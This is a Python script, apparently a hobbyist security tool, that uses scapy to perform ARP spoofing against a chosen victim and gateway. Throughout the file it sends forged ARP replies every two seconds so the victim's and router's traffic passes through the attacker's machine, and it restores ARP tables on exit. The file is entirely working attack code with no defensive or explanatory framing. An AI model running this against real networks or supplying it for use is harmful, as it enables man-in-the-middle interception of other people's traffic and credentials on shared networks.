import optparse
import time
import scapy.all as scapy


# Parse command-line arguments
def get_arguments():
    parser = optparse.OptionParser()
    parser.add_option(
        "-t", "--target",
        dest="target_ip",
        help="Specify Target IP Address"
    )
    parser.add_option(
        "-r", "--router",
        dest="router_ip",
        help="Specify Gateway IP Address"
    )
    parser.add_option(
        "-i",
        "--interface",
        dest="interface",
        help="Network interface"
    )
    options, arguments = parser.parse_args()

    # Validate target IP
    if not options.target_ip:
        parser.error("[-] Please specify Victim IP Address ,Use -t ")

    # Validate router IP
    if not options.router_ip:
        parser.error("[-] Please specify Gateway IP Address ,Use -r ")

    #Validate Interface Name
    if not options.interface:
        parser.error("[-] Please Specify Network interface ,Use -i ")
    return options

# Get MAC address of a device
def get_mac(ip ,interface):
    arp_request = scapy.ARP(pdst=ip)

    # Broadcast ARP request
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")

    packet = broadcast / arp_request

    answered = scapy.srp(packet,timeout=1,verbose=False,iface=interface)[0]

    # Return MAC if response exists
    if answered:
        return answered[0][1].hwsrc
# Send fake ARP reply
def spoof(target_ip, spoof_ip):

    target_mac = get_mac(target_ip,interface)

    arp_response = scapy.ARP(op=2,pdst=target_ip,hwdst=target_mac,psrc=spoof_ip)
    packet = scapy.Ether(dst=target_mac) / arp_response
    scapy.sendp(packet, verbose=False)

# Restore original ARP table
def restore(destination_ip, source_ip):
    #interface = options.interface
    destination_mac = get_mac(destination_ip,interface)
    source_mac = get_mac(source_ip,interface)

    arp_response = scapy.ARP(op=2,pdst=destination_ip,hwdst=destination_mac,psrc=source_ip,hwsrc=source_mac)
    packet = scapy.Ether(dst=destination_mac) / arp_response
    scapy.sendp(packet, verbose=False)

# Main execution
options = get_arguments()
target_ip = options.target_ip
router_ip = options.router_ip
interface = options.interface
try:
    while True:
        # Spoof victim
        spoof(target_ip, router_ip)
        # Spoof router
        spoof(router_ip, target_ip)
        print("[+] 2 Packets Sent")
        time.sleep(2)

except KeyboardInterrupt:
    # Restore ARP tables before exit
    restore(target_ip, router_ip)
    restore(router_ip, target_ip)
    print("\n[-] Exiting The Spoofer")

